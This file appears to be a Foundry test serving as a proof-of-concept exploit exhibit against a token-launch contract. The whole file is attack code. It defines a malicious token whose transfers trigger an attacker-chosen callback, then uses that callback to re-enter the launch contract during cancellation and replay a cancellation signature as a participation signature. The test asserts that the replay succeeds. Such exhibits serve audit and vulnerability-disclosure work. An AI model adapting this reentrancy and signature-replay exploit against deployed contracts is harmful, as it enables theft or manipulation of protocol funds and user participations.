// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract MaliciousToken_441_L07_r1 {
    string public name = "Mal";
    string public symbol = "MAL";
    uint8 public decimals = 18;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address private callbackTarget;
    bytes private callbackData;
    bool public callbackAttempted;
    bool public callbackSuccess;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function setCallback(address target, bytes calldata data) external {
        callbackTarget = target;
        callbackData = data;
        callbackAttempted = false;
        callbackSuccess = false;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        _maybeCallback();
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amount, "allowance");
        allowance[from][msg.sender] = a - amount;
        _transfer(from, to, amount);
        _maybeCallback();
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
    }

    function _maybeCallback() internal {
        address target = callbackTarget;
        if (target == address(0)) return;
        bytes memory data = callbackData;
        callbackTarget = address(0);
        callbackAttempted = true;
        (bool ok,) = target.call(data);
        callbackSuccess = ok;
    }
}

contract Exploit_441_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));

        MaliciousToken_441_L07_r1 mal = new MaliciousToken_441_L07_r1();
        _measureToken(address(mal));

        _setupLaunchGroup();

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(mal),
            CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );

        mal.mint(attacker, 2000e18);

        bytes32 userId = keccak256("attacker-user");
        bytes32 partId = keccak256("attacker-part");

        ParticipationRequest memory pReq = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(mal),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory pSig = _signRequest(abi.encode(pReq));

        vm.startPrank(attacker);
        mal.approve(address(launch), type(uint256).max);
        launch.participate(pReq, pSig);
        vm.stopPrank();

        CancelParticipationRequest memory cReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory cSig = _signRequest(abi.encode(cReq));

        ParticipationRequest memory replayReq = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("replay-part"),
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(mal),
            requestExpiresAt: block.timestamp + 1 hours
        });

        mal.setCallback(
            address(launch),
            abi.encodeWithSelector(Launch.participate.selector, replayReq, cSig)
        );

        vm.prank(attacker);
        launch.cancelParticipation(cReq, cSig);

        assertTrue(mal.callbackAttempted(), "callback not attempted");
        assertTrue(mal.callbackSuccess(), "signature replay did not succeed");
        assertTrue(
            launch.getParticipationInfo(replayReq.launchParticipationId).userId != bytes32(0),
            "no replay participation created"
        );
    }
}
